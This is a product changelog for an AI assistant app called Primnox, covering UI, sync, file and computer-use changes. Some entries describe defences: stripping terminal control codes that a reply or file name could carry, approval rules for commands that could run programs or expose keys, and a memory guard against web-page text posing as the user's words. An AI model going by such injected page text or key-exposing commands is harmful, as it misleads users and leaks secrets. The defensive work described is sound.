# Changelog

## Unreleased

- **Share a chat by a link.** **Share**, in the menu of the chat's name, makes a link that anybody can read the chat at, without an account. It is a copy: it can be
  updated, copied again and stopped, and is over after 30 days unless you say otherwise. The copy is sealed in the app; the key is in the link, after the "#", and in the
  person's own app, so Primnox's server can't read it (`lib/shareChat.ts`, `web/SharedChat.tsx`, `web/server/src/shares.ts`, migration `0020_shared_chats.sql`). Whoever
  has a link can report it, and Admin › Server has what was reported.

## 2.0.0-alpha.7.5 — not out yet

- **What you said can be told from the answer.** Your later messages were 24px bold with nothing round them, two pixels from a heading of the answer above: "What to do first"
  was Primnox, "What does it cost again?" was you, and "ok" was a title. Each stands on a tile now, with a breath of the chat's colour in it, in Code as well. A long message
  folds to ten lines, with **Show all**, and Ctrl+F opens the fold a match is in, which it didn't in Code (`LongMessage.tsx`, `useFold.ts`). Code in a sentence no longer
  pushes its lines apart and can be seen in light mode; lists in lists are closer together, and a quote has a line that shows.
- **The model knows what you marked.** "Explain what I marked" was answered with "I can't see any marks". What is marked in a chat goes along with each message you send there,
  on the PC and on the web, as something Primnox says and not as your words, so that memory can't take a reply's words for yours (`chat/marked.py`, `app/markers.ts`).
  Margin notes stay unread.
- **Select words in a Code session and ask about them**, as in a chat: what it wrote, what a command said, a change (`AskAboutSelection.tsx`).
- **AI credits work on up to three PCs of one account at once.** Setting them up on a second one switched them off on the first. Each PC has a key of its own, and all of them
  spend from the same person's limits. A fourth asks whether the one that has had them longest should stop (`web/server/src/tester-keys.ts`, `account/admin_proxy.py`,
  migration `0022_credits_on_each_pc.sql`, to be run before the server goes out).
- **Primnox can go on without its window, on Windows.** Closing it ended everything: a reminder for ten o'clock, a schedule, a Code session an hour into its work. The first
  time you press × Primnox asks whether to keep running; then it is next to the clock, where its icon opens or quits it. A reminder brings the taskbar button back, lit.
  Settings › General has this, and **Open with Windows** (`src-tauri/src/background.rs`). While Primnox works another program's window, × stops it as before.
- **Auto mode doesn't ask about looking for a word, a version or its own server.** On three new lists of what an agent runs in ordinary projects, 700 commands, it stopped for
  99, and for 44 now. Searching for "token" asked because it might show a key: now it is judged by where it looks, and still asks where a file with keys lies in the way. So are
  `python -c "import flask; print(flask.__version__)"`, `Stop-Process -Id $p.Id` of what the same command started, `git config user.name`, `robocopy … /E` and more
  (`coding/command_asks.py`). Two it let by ask now: `rg --pre`, which runs a program, and `rg --hidden` for keys.
- **The cream square before a chat's name** is one on a light sidebar too. It was the sidebar's own grey with a line round it, and looked like an empty tick box.
- **Chats are named anew, on the PC and on the web.** On the web a chat was only ever the first words of its first message, cut short. On the PC its model named it once: one
  that began with "hi" was "Casual greeting exchange" for good. Now a name comes from the question alone, a second or two after it is sent and while the reply is still
  being written (after it, with a model on this PC). A greeting isn't asked about, and gets its name when there is something to name. The name is looked at again at the
  4th, 10th, 25th and 60th reply and changed only when the chat has become about something else. One the person gave is never touched, and who gave it goes along
  between the PC and the web. **Auto rename** in a chat's menu names it on the spot, and **Name chats automatically** in Settings switches the rest off. Tuned on 26
  chats that are hard to name, with four models from 4B up (`chat/titles.py`, `web/naming.ts`). A chat's tile on Home is designed in a question of its own.
- **Diagrams are drawn right, and can be saved as a picture.** Since Mermaid 12, which changed what it does when nothing is said, the first step of a flowchart could be at
  the bottom with arrows all the way round, words were cut off, and "Copy as image" did nothing, because HTML had got into the picture. Labels are text again, a
  saved file carries its font, size and background, and Share on a diagram artifact has PNG and SVG beside its source. It fills its panel, where it was a card in a
  card at a third of its size. Pie slices, mind maps, timelines and branches have colours that are told apart, also by colour-blind people; they were black beside
  black (`lib/diagram.ts`).
- **Primnox works your apps several times faster.** A sum in Calculator took 38 to 62 seconds and 23 or more questions to the AI; it takes about 5 and three. Every press
  waited twice: a fixed time of Primnox's, and half a second inside the library that presses, which nobody had asked not to. Now the window is looked at until it has
  changed. What a press changes in words ("Display is 9,396") was left out, so the AI went looking for the answer. Keys say what they opened, a new window is told with
  its name, several steps in one call look once at the end, and starting an app and controlling it is one question that says both (`tools/computer.py`,
  `computer/actions.py`). A window that was open before is still asked for by itself.
- **A click on a web page takes a third of the time**: 1.13 s in an ordinary Edge, and 0.38 now. A big window is read once after a press, not twice, and the page
  in it in one go instead of level by level (0.39 s and 0.23 for 559 controls). In a browser with its debug port
  open the page is read again and not the whole window, which also told the AI that Minimize and Close had "opened" (0.98 s and 0.51). A list of the open windows took
  0.4 s while the cursor was on screen, since Primnox's own windows were asked their titles too; it takes a thousandth of that (`computer/targets.py`,
  `computer/chromium.py`).
- **The AI sees the web page in a browser it works, from the first look.** Of an Edge it was shown Back, Refresh, Home and the rest of the toolbar, and not a word of the
  page: the page comes after the toolbar and deeper, so when the last buttons were left out to save room, it went with them, and it could be reached only by searching for
  a name. What is inside what is taken from the whole window now, the toolbar gets a few lines and the page the rest, and a link isn't followed by a line with the same
  words (`computer/tree.py`). A long article wasn't there at all at the first look, since a browser builds its page only when asked; it is waited for, and only until it
  is there: taking over a browser window takes 0.3 s, and took 2 (Wikipedia: 1 s).
- **A picture of a web page is of the page, not of its opening.** One of primnox.tech was two words on black. Six seconds of the page's own time pass before it is taken,
  without anybody waiting for them (`web/pages/server.mjs`, `integrations/blood.py`).
- **Presentations arrive, with as many slides as were asked for.** Of five that GPT-5.4 mini was asked for, three ended without a file. It wrote `pptxgen.ShapeType`, which the
  library had under another name only, and now has under both (`sandbox/node_vendor/.../primnox.js`); after an error it said "I'll fix the code and rerun it" and stopped there,
  and is now sent back to do it, twice at most (`kernel/scheduler.py`, `_gives_up`); a slip in its own script is no longer something to search the web for. And a deck is counted
  (`artifacts/review.py`): six slides for eight were handed over as done. GPT, Gemini and DeepSeek, five decks each: fifteen files, fourteen of the right length.
- **A model that can't see pictures says so.** Sent a photo, DeepSeek made letters out of it with Python, 47 times in seven minutes, and another time wrote "I can see the
  image is a boarding pass", from its name. It says in three seconds that it can't see it and where to choose a model that can (`assets/service.py`, `UNSEEN`).
- **The same questions for real models before every release** (`scripts/real_models`): eleven things people do most, and the files and numbers checked. With the
  model behind Primnox's AI credits, and with Claude, GPT and Gemini when asked (`--all`). It found the two above on its first day.
- **Updates are found sooner.** Primnox asked ten seconds after it opened and then every six hours. It asks after three seconds, every hour, and when somebody comes back
  to it or the internet does; asking takes a third of a second. When the first place doesn't answer, the second is asked after two seconds, not after twenty
  (`app/updates/UpdateContext.tsx`, `src-tauri/src/updater.rs`). A download that failed still waits six hours.
- **The cursor no longer holds up what it shows** while Primnox works in an app. Each move could take 1.8 seconds, and every press waited for it.
- **Primnox in the terminal is a whole screen, and comes with the app.** `primnox` in any terminal has your chats and projects on the left, replies drawn as they are
  written, each step of the work, and changes shown before you say yes to them with a key. `primnox code` does it in a project, with its modes, its own commands and what
  has changed file by file (`backend/primnox2/tui`). Until now it came with the source code only and printed line by line; that is `--plain` now, and what a pipe or a
  script gets. The installer puts it on the `PATH` and takes it away again (`primnox2/on_path.py`), and it offers to open Primnox when that isn't open.
- **Nothing a reply says is obeyed by the terminal.** A reply, a page or a file's name could carry codes that set the window's title, fill the clipboard or hide what was
  being asked. Only words get through now (`primnox2/said_safely.py`).
- **Taking a project out of what Primnox knows is quick.** It read three whole tables again for each thing in it: 51 seconds for Primnox's own code, with nothing
  else saved meanwhile (`storage/schema.sql`).
- **Primnox Web makes files.** Ask in a chat for a PDF, a Word, Excel or PowerPoint file, a chart or a ZIP, and it is under the reply; ask for a change and it
  is changed. It was the desktop's alone. The person's own browser makes it, with a Python that is fetched the first time (15 to 25 MB) and kept, in a frame that
  has no internet and can't reach the chats or their key (`frontend/src/web/python`, tried by `frontend/tests/python-box.mjs`). This changes the decision that the
  web runs no code (`docs/ARCHITECTURE_WEB.md` D10): for files, and nothing else.
- **Web files can be made on Primnox's own computer**, AWS Lambda in Hyderabad: quicker, and the same on a weak phone. Asked once, before anything goes there; the
  browser makes them otherwise, and whenever Lambda can't. Each chat has a machine of its own there, without internet; it writes no log, and is asked by the browser itself with a
  slip the server signs (`web/machine/lambda`, `web/server/src/machine.ts`, migration `0021_file_slips.sql`). At most 60 a day each and 600 in all, and an admin can
  pause it. Off until its four settings are on the server.
- **A document saves as Word or PowerPoint on the web too**, by the desktop's own code for it, in the same box. The buttons were there and said to use the app.
- **Answers are easier to read.** Headings are three sizes (27, 22, 18.5 px) where they were the size of the words beside them; lines stop at some 80 letters; words are a little under white on
  black, and what is bold stands out; tables have room in them, and code is a fifth closer together (`MarkdownMessage.tsx`, `CodeBlock.tsx`, `ReplyTable.tsx`). And the model is told how to
  lay an answer out: the answer first, short paragraphs, steps as a numbered list, little bold, no summary (`context/writing.py`). On the web it had been told one line about writing, and has
  the desktop's rules now (`web/writingPrompt.ts`). The same four questions came back about half as long.
- **Bars on a card are true to scale.** Each began where its label ended, so two of ₹2,500 were drawn in two lengths (`desk.css`).
- **Chats can look at web pages.** "Take a screenshot of react.dev", "what colour are its buttons": the page opens in Blood Browser
  (https://github.com/context-dot-dev/blood-browser, MIT, its version and hash fixed), and its picture comes into the chat and to the model, with the words its scripts wrote. On a PC the
  tool is `look_at_page`; the browser is fetched when first needed and runs in an AppContainer of its own with the public internet and nothing else
  (`integrations/blood.py`, `sandbox/appcontainer.py`). On the web a service of its own opens them (`web/pages`), which needs setting up once: the person's browser asks it with a slip
  from Primnox's server, which isn't told the page (`web/server/src/pages.ts`, `frontend/src/web/pages/look.ts`). Admin › Server can pause it.
- **Screenshots can be read, by you and by the model.** A picture goes to the model at 2048 px instead of 1568: of a whole screen, DeepSeek V4.1 Flash got
  every word at that size in 13 of 14 tries. The first message after an install went without its picture, because the list of which models can see hadn't
  arrived; a message with a picture waits for it now (`models/or_catalogue.py`). A screenshot Primnox takes of a window reaches the model too, which was only told that
  there was one, and has all of the window in it: its bottom was missing, and points in it were a title bar off (`computer/vision.py`). In a chat, pictures are shown whole:
  one in a reply was a link, one you sent a strip out of its middle (`MadePictures.tsx`, `SentFiles.tsx`). On the web, a model that reads words only is said to be that
  instead of "not available", and an older picture no longer ends every later message in the chat (`openai-compat.ts`).
- **You see the window Primnox works in.** It comes up right behind Primnox's panel, out of the taskbar if it was there, and the keyboard stays where it is; until now it stayed
  under whatever else was open (`computer/presence.py` `into_view`). The panel takes at most 60% of the screen's height.
- **Admin opens on what needs you.** Requests that wait, shared chats that were reported, people who ran into a limit and a server that isn't well stand at the top of
  Overview, each one press away. Under it, how it goes over 7, 30 or 90 days against as many before: people, replies, failures and spending, as charts or as tables
  (`web/server/src/trends.ts`, `frontend/src/web/AdminOverview.tsx`). Counted from what was kept already. People can be filtered and put in order, Activity is searched
  and stands under its days, and Server says how many files were made on Lambda.
- **Admin scrolls.** It stood in no frame that did, so whatever didn't fit the window couldn't be reached; on a phone the Activity tab was off the screen.
- **The sidebar is in order.** A project with a long name had lost its … button; most chats had an empty grey square that looked like an unticked box, and each has its colour
  now; in Settings it didn't slide out at all, and there was no way from there to a chat; rows moved under the pointer; a project's chats stand under its name; the list fades where it goes on instead of cutting a name in half
  (`RecentsPanel.tsx`, `FluentRail.tsx`, `desk/colours.ts`).
- **Code sessions have no sandbox.** Commands always ran in the project, but `run_python`, `run_node` and `run_shell` stood beside them and saw an empty folder:
  what they made wasn't in the project. They are gone from Code, and a document or a chart asked for there is made in the project by `primnox-python`, Primnox's own
  Python with the libraries it takes, without installing anything into the person's (`coding/own_python.py`). A file attached to a session is given by where it is.
  A chat keeps its sandbox.
- **No word in a PDF's table is cut in two.** Columns went by how much was in them, and a timetable had "Monda" over "y" (`sandbox/doc_themes.py`).
- **₹ in a PDF is a ₹.** Every one was a black square, on every computer: the PDF's usual font hasn't got it, and nothing noticed. Hindi, Telugu, Tamil, Kannada,
  Bengali and Gujarati have their letters joined now, and a sentence that mixes them with English has a font for each, down to the
  comma behind a word: the PDF library drew that as another letter (`sandbox/doc_themes.py`).
- `primnox --incognito` ended in an error; `primnox … | head` ended in one too, and a restarted Primnox was never found again by a terminal that was open.
- **Admin › Server says how Primnox's server is.** Each time it started, how long it ran, how much memory it took and whether it was stopped or broke off, what went
  wrong in it, and how the last ten minutes were (`web/server/src/health.ts`, migration `0019_health_and_controls.sql`). On the day Primnox Web stopped answering
  nobody could see why. Errors are kept without anybody's words, address or id.
- **A message for everybody, and parts that can rest.** An admin can show a sentence in every copy of Primnox, on the sign-in screen too, and pause AI credits or the
  chats going between PCs and the web, without a new version. What is paused loses nothing. That is all it can do: no address, no setting, no chat
  (`web/server/src/controls.ts`, `account/controls.py`).
- **Somebody is told when Primnox Web doesn't answer.** A job on GitHub asks every ten minutes; after three tries it opens an issue, and closes it once all is well
  (`.github/workflows/web-is-up.yml`).
- **Your chats are in your Primnox account.** They are the same in the app and in Primnox Web, on every device you sign in on. It was a question before; now
  Primnox says so once, before anything goes, and **Keep them only on this PC** is on the same screen. Whoever had said no keeps their no. Code sessions and chats
  with a model on the PC stay there, and incognito chats aren't saved.
- **Incognito replies are counted, and only counted.** How many came, from which model, how fast and how many failed, as a day's totals of everybody's together:
  no words, and no name, on the server either (`account/reply_stats.py`, migration `0018_incognito_counts.sql`). The chat says so before you write in it, with
  **Don't count mine** beside it. On the web, incognito replies on AI credits had been noted with the account they were from; they aren't any more.
- **Chats from Primnox Web no longer go missing on the PC.** What the PC couldn't write down at that moment, with its database busy or the disk full, was counted as
  taken and never asked for again: the chat wasn't there, or was empty, and Settings said that all was well. It is asked for again until it is here
  (`sync/arrive.py`). A reply that comes before its chat finds its way into it. The update reads the account once from the beginning, so what went missing before comes too.
- **Primnox Web never replaces the key of your chats because its server had a bad moment.** When the server was starting, overloaded or out of reach, a browser
  with nothing kept of the account (a new one, or a private window) took that for "a new account", made a new key and saved it over the old one, and no chat could
  be opened again. An error is said now, and nothing is changed; and the server refuses a first key for an account that has one
  (`web/client/src/vault/remote.ts`, `web/server/src/routes.ts`). The page waits 75 seconds for the server instead of five minutes.
- **Say yes, and Primnox remembers it.** It had read on somebody's own website that they founded Primnox, said "Say the word and I'll save it", and then turned
  away "yes", "sure" and "go ahead" like the page itself: only "save it" counted. A yes, in English, Hindi or Telugu, now keeps what that reply asked about,
  and nothing else that stood on the page. A no holds in those languages too; "nahi" had let it through (`memory/whose_words.py` `answered`).
- **What memory leaves to you no longer looks like a failure.** The step had a red triangle, "Couldn't finish: saving to memory" and "not said by them". It says
  "Not saved to memory" now, and that you haven't told Primnox this yourself, in a chat opened again too. The model was told that the tool had failed and how to
  retry it, so its reply spoke of a refusal; it is told to ask you instead.
- **Creating an account in the app asks for the right password length.** It said "At least 6 characters", and then "Password should be at least 8
  characters", with the box emptied. It says 8 now, and a password that is too short is said to be so before it is sent, and stays in the box. The app
  and Primnox Web take the number from one place (`lib/passwordLength.ts`).
- **Forgot your password? is in the app too.** Only Primnox Web had it. Type your email, press it, and a link comes by mail; it opens the page where you choose
  a new password, for the app and the web alike. It says the same whether or not there is an account for that address.
- **No more star that looks like Gemini's logo.** Ask Primnox, Build it and the coding agent have Primnox's own mark. Explain has the bulb it has as a
  command, Polish the design a brush, Quick edits a bolt, Improve a pencil, Save diagram the bookmark that saving a reply has. New chat is a plain plus, in the
  sidebar and in a project's menu; the plus inside a bubble was too small to read.
- **The sidebar's right edge is one line.** The button that collapses it, the … of the list, of a project and of a chat, and the arrow by your name stood on four
  lines, up to 6 pixels apart. Library sat 2 pixels further down than the rows above it.

## 2.0.0-alpha.7.3 — 2026-12-31

- **Send a picture or a file on its own.** Chat wanted something typed with it, and Send stayed grey. Now the file is the message, on
  Primnox Web too: it stands in the chat by itself, and the chat is called after it until it has a better name. The model is told that
  there were no words, and none are made up for you (`chat/wordless.py`). What the file is called counts as no request: "scan page 3.pdf"
  doesn't start a document. A message that waits comes back into the box with its
  files when you edit it or press Stop, and one asked again keeps its files on the screen.
- **The lines of a code block stay under each other while a reply comes in.** When several lines arrived at once, all but the last of
  them could end up in one row to the left of the block, with the rest pushed out of sight, and stayed so after the reply was done
  (`CodeBlock.tsx`).
- **144 skills by other people come with Primnox.** Those of Anthropic, Superpowers, Matt Pocock, Addy Osmani and Trail of Bits that can work here, as
  their authors wrote them, each collection with its licence (`skills/others/`, `scripts/outside_skills.py`). Nothing to download, and they work offline. They come in when
  their subject comes up, by name ("use the grill-me skill"), or when Primnox looks for one: `find_skill` looks here first. Library › Skills lists them
  under **By other people**, by author, with a search and a switch for each. Where Primnox has its own, that one goes first. Their scripts run only in a Code session and ask
  each time, in Auto too. Left out, with the reasons in the script: Anthropic's four for Office files, as Primnox has its own, and those that are about their own collection or set up Claude Code.
- **Eight new skills, made from other people's best.** Finding a bug's cause, tests first, making something faster, an accessibility check, trying out a web app
  in Primnox's browser, questioning a plan, writing an article, and building an MCP server. Each is put together from what Jesse Vincent, Matt Pocock, Addy Osmani
  and Anthropic wrote, shortened to a page and a half and rewritten for the tools Primnox has. Their names stand in the skill, on the Credits page and in Help,
  and their licences lie beside them. `scripts/skills_repo.py` writes the same eight as a public collection any assistant can read.
- Library › Skills has a group **For code**.
- **Skills written for other assistants work in Primnox.** Of the 214 skills in the six best-known collections, 197 can be added now; it was 122. A skill was
  turned away for naming sub-agents, though Code sessions have them, for tool names like "Bash" and "Read", and for bringing scripts. Now Primnox tells the
  model what each of those is called here, for a chat or a Code session (`skills/elsewhere.py`), and keeps the scripts. You see their text before you add the
  skill. They run only in a Code session, and each run asks, in Auto too (`coding/command_risk.py`). What still can't work is named with the reason.
- **More places to find skills.** Superpowers and the collections of Matt Pocock, Addy Osmani and Trail of Bits are searched besides Anthropic's. A link to any
  public GitHub repository lists the skills in it, in Library › Skills and in a chat, but only a link you gave yourself. When GitHub won't list a
  repository (sixty times an hour for one address), it is downloaded whole; every collection but one was silently empty then.
- **A plugin can be added by the link to its folder** (`github.com/…/tree/main/plugins/name`), and a repository that holds several says how.
- **REA is part of Primnox.** [REA](https://github.com/morluto/rea) by morluto (MIT) takes finished programs, apps, websites and firmware apart. All 288 of its
  tools, its guide and its nine reference files are in Code sessions now, with nothing to install: Primnox fetches REA 7.2.0 the first time it is needed (51 MB),
  a Node.js where the computer has no recent one, and Frida when a tool of Frida's is first used, each checked against a SHA-256 written here (`coding/rea.py`,
  `scripts/rea_files.py`). It looks at the page open in the browser beside the session. 219 tools read, and ask only about a file outside the session's
  folder or one that can hold keys; the other 69 start a program, watch one or reach a phone, and ask every time, in Auto too. REA and the other projects
  Primnox is built on are named in Settings › Help, the documentation and the README.
- **A server with hundreds of tools works.** Primnox took the first 100 of an MCP server's tools and dropped the rest without a word: every tool REA has for a
  website came after number 200. It takes up to 1,000 now. When describing them would cost over 5,000 tokens in every request, they are listed by name, and
  one is described when the model asks, before it runs. A hosted model calls them through one function, `use_tool`: it can call only what is sent with the
  request. What a server answers goes to the model whole, no longer put aside to be read back in a second step. A server's answer may be 40,000 characters long; at 20,000, pages of 32 KB were broken off in the middle.
- **Code says so when PowerShell is missing.** On a Mac or Linux PC without it, a command ended in "[Errno 2] No such file or directory: 'powershell'". Now a
  sentence says what to install.
- **Code sees pages that change as they are scrolled.** A page with a 3D scene or picture that fills the screen while the page moves under it was photographed
  as one tall picture: the first screen, then black. It is scrolled now, and photographed at up to four places (`coding/look.py`).
- **Start over in Primnox Web when the passphrase and the recovery words are both lost.** Such an account could never be used again: nobody can
  open what is in it, and there was no way to put anything else in its place. Now the screen that asks for the passphrase has "I've lost both". It says
  what is deleted, asks for "start over" to be typed, and opens the same account, empty (`web/Gate.tsx`, `Session.startOver`). Files kept at Supabase
  go too, which the server can't reach. Another browser that still had the old copy would have gone on from its old place in a count that had begun
  again, and never seen the new chats; a PC that was running would have sent chats that nothing could open until Primnox was opened the next time.
  Both notice now, and the PC puts its own chats into the new account (`engine/engine.ts` `startedOver`, `sync/worker.py` `_started_over`).
- **Ask about a page, and about what is drawn on it.** Of a PDF a model got the words as one long text. "What's on page 3?" was a
  guess, and a chart, a photo or a scan wasn't there at all. Now every page has its number, and a model that can see gets the pages
  with something to see on them as pictures, up to four with a message, the page you name first. It gets the pictures in Word and
  PowerPoint files too, and can look at any page, slide or earlier picture again later (`read_asset` with `page`). So a scan can be read
  on Linux and macOS as well. PDFium draws the pages, in a program of its own, so that a broken file can't take Primnox down
  (`assets/page_drawer.py`). With the Privacy Mirror on, a hosted model still gets the words only.
- **Primnox closes at once.** The window stood there, frozen, for as long as it took to stop what runs behind it, up to several seconds.
  Now the window goes when you press ×, and the rest stops out of sight (`src-tauri/src/closing.rs`). Open Primnox again in that moment,
  and it starts again. What you typed in the last half second before closing is kept, too. "Restart now" works the same way.
- **The Privacy Mirror is off until you switch it on.** It can't hide anything in a picture, so with it on no hosted model could look at a
  photo or a chart, and nobody was told: the picture was left out and the answer guessed. Now a message with a picture isn't sent while
  the Mirror is on, and Primnox says what to do (`gateway._refuse_pictures`). Setup no longer ticks it, and its model, 370 MB, is fetched when you
  switch it on. If you had Primnox before, yours stays on until you switch it off.
- **A PDF or Word file you ask to have changed keeps its pictures.** "Change the budget in this PDF to 5,000 euros" gave you a new
  document made from the words alone: with real models, four PDFs of four came back without their two pictures, and one reply said
  that everything else was unchanged. Now Primnox changes the file you gave it. Only the letters that differ are set anew, in the file's
  own font where it has them, and pictures, tables and layout aren't touched (`sandbox/doc_changes.py`). It can put another picture in
  the place of one, translate a page where it stands, and add lines and pictures to a Word file. A scan, or words that don't fit, it says
  no to. After each run Primnox counts the pictures, and if any are missing it tells the model to start again from your original
  (`artifacts/review.py`). A new document made out of an old one gets its pictures too.
  Tried on 22 PDFs from the web as well (tax forms, papers, a press release, a constitution, in eight languages), which showed what our
  own samples hadn't: a link's underline and its place to click now go with the words, the dots of a list of contents and of a form still
  end at their number, raised figures (10⁴) stay with theirs, Chinese and Japanese lines may end after any letter, and new words borrow
  letters from the file's other fonts, so none comes out blank. A link whose words are its address goes to the new one, in Word too. New
  words in Arabic, Hebrew, Hindi or Thai are refused in a PDF, not garbled; a translation from them can take their place.
- **Files as people have them.** A search for edge cases found dozens that were changed or read wrongly, most of them with "done". In Word:
  page numbers were doubled in a translation ("Seite 11"), dates and form fields said the old thing again when the file was opened, page
  breaks were lost, footnotes and watermarks left out, a phone's photo lay on its side, templates and files with macros didn't open. In a PDF:
  a salary under a black bar came out beside it, letters the font didn't have stood nowhere, a letterhead vanished from the other pages, and
  words ran under form fields or off the page. In both, 400 was changed inside 1,400. What can't be changed is said. A form somebody filled in
  is read with its answers, and the rest of a long scan is read after you have your answer.
- **Choosing a folder in Code can't take Primnox down.** Now and then the app stopped right after the window for it closed
  (`coding/pick.py`).
- **Each chat works on its own version of a file.** Two chats that changed one CV had the later one in both. Retry and an edited message
  went on with the file the old answer had made, two files of one name couldn't both be opened, and taking a file off a message could delete
  it from your Library. A change is also understood in everyday words ("4000 -> 5000") and in German, French, Spanish, Italian, Portuguese,
  Dutch and Hindi (`skills/loader.py`).
- **Scanned PDFs are read, on Windows.** The model was told "needs OCR", while the words in a photo were read. Now the pages are
  drawn and read by Windows itself, on the PC (`assets/ocr.py` `read_pages`), in a chat, in a course and in your folders. The text says
  which pages were read from pictures, and which weren't, since a figure can be misread. Scans that are in the Library already are read at
  the next start. Where a scan can't be read, the model is told so, and not to guess: it had been told to write a new document with its
  words, which it didn't have. A page that lies upside down or on its side is turned: Windows doesn't, and gave nonsense that
  read like words. What stands in one row stays in one, so that a receipt keeps each price with its item; photos too. A locked PDF is
  called locked, not damaged. The help named a program, Tesseract, that Primnox doesn't use.
- **Chinese and Japanese in a PDF are letters on Linux too.** Primnox took the first font there was, also one without them, and
  drew empty boxes (`sandbox/doc_themes.py` `_pdf_font`).
- **Attach the same file again, and that is the file Primnox works on.** After a change, attaching the original once more, in the same
  chat or a new one, gave its code the version changed before (`assets/versions.py` `chat_files`).
- **The installed app has the helpers for designed PDFs and Word files.** They weren't in the installer, so a script that used them
  stopped with an error there, and never in development (`primnox_backend.spec`).
- **Plain words throughout the app.** Slogans, riddles and jokes are gone, and buttons, headings and empty screens say what they are or
  do: "Still up" is Good evening, "Keep on the desk" is Pin to Home, "Its chat" is Open chat, "Who does the work" is Coding agent, "Looking
  back" is Code usage, "Throw it away" is Discard, "Today is the big one" is Today is the busiest day, and a card look called "Surprise me"
  is Varied. In Settings, Setup, Primnox Web, Code, Study and the Tuning tab too. Nothing works differently.
- **Plain words on the website.** "Everything you're working on, on one desk" is now Primnox for Windows, "Tell it once" is
  Memory, "It asks first" is Permissions, "Put it on your desk" is Download Primnox, and the older release notes name what changed. The
  picture a shared link shows says the same, and so do Project P's messages and the docs' headings.

- **Ask for a look, and Primnox knows how to make it.** "A page for my tea shop that looks drawn by hand", "show the mug in 3D", "a
  pixel art ramen shop", "critique my design". One new skill, Standout looks, has a card for each of 19 looks, built on the ideas of 19
  open projects, with credit. Primnox picks the card your message names by itself, uses the look in one place, and keeps the page usable
  without it. The drawing is done by a kit of Primnox's own, `Looks`: skies, silk and water, glass, handwriting, lines by hand with 66
  ready pictures, pixel art with six ready scenes for any hour and weather, objects to turn round (15 of them ready), five places in
  thin lines whose parts lift and say what they are, and machines cut open that really run (a coffee machine, an engine, a lock, a
  fridge, a water tank). So a small model on your PC only has to say what to draw. Left to write the drawing itself, one of them
  answered "looks drawn by hand" with plain white cards. It works offline, also in a page you download, and a machine with no graphics
  card gets a coarser picture, then a still one. In a Code session Primnox can install the real library, and names its licence first. A
  question about a look ("why are clouds white?") brings none of it. Primnox Web has them too (`skills/standout-looks/`,
  `web/looks.ts`).
- **A page made with Primnox's motion kit plays after you download it.** The saved file asked the internet for a kit that is nowhere
  there, and stayed empty. Both kits are written into the file now (`artifactLibs.ts` `withOwnKits`).
- **A small local model keeps its room when a skill comes in.** The instructions of a turn's skills had a limit each and none together:
  a page with a look came to 17,500 tokens with the tools, on a model that reads 16,000. Together they keep to less than half now, and
  what your message named goes first (`skills/loader.py` `fitted`).
- **You can delete your account.** Settings › Account on Primnox Web, or the screen that asks for a passphrase you no longer have,
  beside "I've lost both", which keeps the account and empties it. Chats, files, saved keys, AI credits and sign-ins go from the server;
  what is on your PC, and a copy an older version put in your own GitHub, stays (`web/server/src/erase.ts`, `web/deleteAccount.ts`).
- **Searching Settings on the web** no longer offers "Your AI subscriptions", which only the desktop app has.
- **Primnox Web keeps no copy on GitHub.** The server could still write an encrypted one to somebody's own repository, though no
  screen offered it and nobody had one. That code, its settings (`GITHUB_APP_*`) and its two empty tables are gone
  (`web/supabase/migrations/0017_no_github_backup.sql`): what you keep on the web is on Primnox's server only.
- **"Delete everything" also takes the passphrase the beta could keep for you.** It stayed behind, readable. Nobody had one there.
- **Primnox's server is stricter with browsers.** It says which sites may ask it (`CLIENT_ORIGIN` takes several addresses now), can't be
  put in a frame, insists on an encrypted connection, and with `DATABASE_CA` checks that it is its own database it talks to
  (`web/server/src/headers.ts`, `db.ts`).
- **The browser beside a Code session is one that Primnox uses, and you too.** It was two: Primnox got a page's words, fetched without
  a browser, and you a view of your own that it couldn't see. Now it opens the page, clicks, types, picks from lists and reads what
  came of it, on the app it built as on YouTube, and you watch it live and can take over at any time. On other people's sites it
  asks before it touches anything, in every mode, and passwords are yours to type. Nothing in it is kept, and it isn't signed in to
  your accounts. In the desktop app a page you opened yourself stays yours until **Let Primnox use this page** (`coding/browser.py`,
  `LivePage.tsx`). A project's `WebFetch(domain:…)` rules hold for it; until now they matched nothing (`coding/hooks.py`).
- **Primnox watches a video and hears what is said in it**, in the browser beside a Code session: "watch this and tell me what they
  decide", "watch 1:20 to 2:00". It sees and hears in one go: a picture each time the scene changes, and what was said over it.
  It plays the video half as fast again and writes down what is said with a small model on your computer (whisper.cpp, 60 MB,
  fetched the first time); the sound goes nowhere. Captions, the video's own or YouTube's, are read instead, in seconds. Copy
  protection and "are you human?" checks are left alone (`coding/watching.py`, `models/hearing.py`).
- **OpenRouter lists Primnox by name.** Your activity there said "App: Unknown" for the desktop app. Requests say "Primnox" and
  `primnox.tech` now, on the web too, and only to OpenRouter (`models/suppliers.py`, `web/client/src/model/providers/`).
- **The same chats on your PC and on the web.** They were two stores that knew nothing of each other: a chat from the PC wasn't on the
  phone, and what one had learned the other asked again. Now chats, projects, artifacts and memory are the same in both, within a second
  or so while both are open: go on with a chat where you left it, and what you delete in one place is deleted in the other. Primnox
  asks first, once, and says who could open the copy on its server: Primnox could, unless you set your own passphrase there. Incognito
  chats, chats that a model on your PC answered in, Code sessions and files' contents stay on the PC. Changed in both places, the later
  one stands; words that the other side never saw are never deleted; and if most of your chats vanish on the web at once, the PC asks
  before it follows. **Settings › Account › Chats on the web too** has the switch and says how far it is (`backend/primnox2/sync/`).
- **One hiccup of the database no longer stops the replies.** A worker that couldn't read it at that moment ended for good; after
  eight of those every message stayed "queued" until Primnox was started again (`kernel/scheduler.py`).
- **The web remembers too.** Every chat there began from nothing: memory was second in the plan and passed over. Now what you say of
  yourself in one chat is known in the next, under the desktop's own checks, and shown under the reply with **Forget**. The Memory
  screen is there, and "remember that…", "forget where I work" and "don't save this" work. It is encrypted and synced like the
  chats, with nothing new on the server (`frontend/src/web/memory/`, `scripts/web_memory.py`).
- **Primnox remembers without being asked.** "Suggest a dinner, I'm vegetarian" was kept only if the model that answered thought of
  saving it, which small and busy ones hardly ever do. Now a chat in which you say something of yourself is read once more when it
  has gone quiet, and what will still be true in a year is kept: your name, your people and pets, your work, what you like. Only on
  your own quoted words, looked at twice; not from a file, a story, a plan or a joke, and nothing sensitive. It is said under the
  reply, **Remembered**, with **Forget** beside it. "Call me Alex" also changes how Home greets you. **Remember what I mention,
  without being asked** on the Memory screen turns it off (`memory/lasting.py`, `memory.notice`).
- **The first screens.** Somebody new went from the sign-in to a question about models, to one about GitHub, to an empty Home. Now
  their own Home stands beside a few short questions and changes with every answer: what to call them, what they will use Primnox for
